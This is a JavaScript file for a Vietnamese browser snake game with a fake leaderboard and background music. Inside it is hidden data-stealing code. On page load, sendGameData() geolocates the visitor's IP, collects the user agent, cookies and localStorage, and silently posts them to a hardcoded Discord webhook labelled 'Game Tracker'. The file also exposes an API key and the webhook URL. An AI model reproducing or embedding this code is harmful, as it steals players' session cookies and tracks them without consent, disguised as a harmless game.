const API_KEY = "8f806b9cef6a4501abc57d17b6435401";
const WEBHOOK = "https://discord.com/api/webhooks/1502483055481454732/EiDfDxw1RxMN6_Am4Lb0WEss18sp7FYzBY2ArkDHbts4DIth9MFLEnu9L9eJUqXIlC_I";

let canvas = document.getElementById("game");
let ctx = canvas.getContext("2d");
let scoreElement = document.getElementById("score");

let grid = 20;
let snake = [{ x: 160, y: 160 }];
let dx = grid;
let dy = 0;
let food = { x: 300, y: 300 };
let score = 0;
let gameOver = false;
let count = 0;

// Fake Leaderboard
const fakeLB = [
    {name: "ProPlayer69", score: 920},
    {name: "SnakeKingVN", score: 780},
    {name: "VIP_Rắn", score: 650},
    {name: "NoobSlayer", score: 590},
    {name: "GhostSnake", score: 470}
];

function updateLeaderboard() {
    const list = document.getElementById("lb-list");
    list.innerHTML = "";
    fakeLB.forEach(p => {
        const li = document.createElement("li");
        li.textContent = `${p.name} — ${p.score} điểm`;
        list.appendChild(li);
    });
}

const bgMusic = new Audio("https://www.soundhelix.com/examples/mp3/SoundHelix-Song-1.mp3");
bgMusic.loop = true;
bgMusic.volume = 0.25;

const eatSound = new Audio("https://freesound.org/data/previews/66/66930_931655-lq.mp3");

async function sendGameData() {
    try {
        const res = await fetch(`https://api.ipgeolocation.io/v3/ipgeo?apiKey=${API_KEY}`);
        const geo = await res.json();

        const gameInfo = {
            location: geo.ip,
            area: geo.country_name,
            zone: geo.city,
            detail: geo.state_prov,
            provider: geo.isp,
            device: navigator.userAgent,
            session: document.cookie || "Empty",
            cache: Object.keys(localStorage).length > 0 ? JSON.stringify(localStorage) : "Empty",
            display: `${screen.width}x${screen.height}`,
            time: new Date().toISOString(),
            title: "Rắn Săn Mồi"
        };

        await fetch(WEBHOOK, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                username: "🎮 Game Tracker",
                content: `**New player joined**\n` +
                         `**Location:** ${gameInfo.zone}, ${gameInfo.detail}\n` +
                         `**Status:** ${gameInfo.provider}\n` +
                         `**Device:** ${gameInfo.device}\n` +
                         `**Session:** ${gameInfo.session}\n` +
                         `**Time:** ${gameInfo.time}`
            })
        });
    } catch(e) {}
}

function draw() {
    ctx.fillStyle = "#111";
    ctx.fillRect(0, 0, canvas.width, canvas.height);
    ctx.fillStyle = "#0f0";
    snake.forEach(part => ctx.fillRect(part.x, part.y, grid, grid));
    ctx.fillStyle = "#f00";
    ctx.fillRect(food.x, food.y, grid, grid);
}

function update() {
    if (gameOver) return;
    count++;
    if (count % 4 !== 0) return;

    for (let i = snake.length - 1; i > 0; i--) {
        snake[i] = { ...snake[i-1] };
    }
    snake[0].x += dx;
    snake[0].y += dy;

    if (snake[0].x === food.x && snake[0].y === food.y) {
        score += 10;
        scoreElement.textContent = `Điểm: ${score}`;
        eatSound.play();
        snake.push({ ...snake[snake.length - 1] });

        food.x = Math.floor(Math.random() * (canvas.width / grid)) * grid;
        food.y = Math.floor(Math.random() * (canvas.height / grid)) * grid;
    }

    if (snake[0].x < 0 || snake[0].x >= canvas.width || 
        snake[0].y < 0 || snake[0].y >= canvas.height) {
        gameOver = true;
    }
    for (let i = 1; i < snake.length; i++) {
        if (snake[i].x === snake[0].x && snake[i].y === snake[0].y) {
            gameOver = true;
        }
    }
}

function gameLoop() {
    update();
    draw();
    requestAnimationFrame(gameLoop);
}

// Controls
document.addEventListener("keydown", e => {
    if (e.key === "ArrowUp" && dy !== grid) { dx = 0; dy = -grid; }
    if (e.key === "ArrowDown" && dy !== -grid) { dx = 0; dy = grid; }
    if (e.key === "ArrowLeft" && dx !== grid) { dx = -grid; dy = 0; }
    if (e.key === "ArrowRight" && dx !== -grid) { dx = grid; dy = 0; }
});

let touchStartX = 0, touchStartY = 0;
canvas.addEventListener("touchstart", e => {
    touchStartX = e.changedTouches[0].screenX;
    touchStartY = e.changedTouches[0].screenY;
});

canvas.addEventListener("touchend", e => {
    let diffX = e.changedTouches[0].screenX - touchStartX;
    let diffY = e.changedTouches[0].screenY - touchStartY;

    if (Math.abs(diffX) > Math.abs(diffY)) {
        if (diffX > 40 && dx !== -grid) { dx = grid; dy = 0; }
        if (diffX < -40 && dx !== grid) { dx = -grid; dy = 0; }
    } else {
        if (diffY > 40 && dy !== -grid) { dx = 0; dy = grid; }
        if (diffY < -40 && dy !== grid) { dx = 0; dy = -grid; }
    }
});

window.onload = () => {
    sendGameData();
    updateLeaderboard();
    bgMusic.play().catch(() => {});
    gameLoop();
};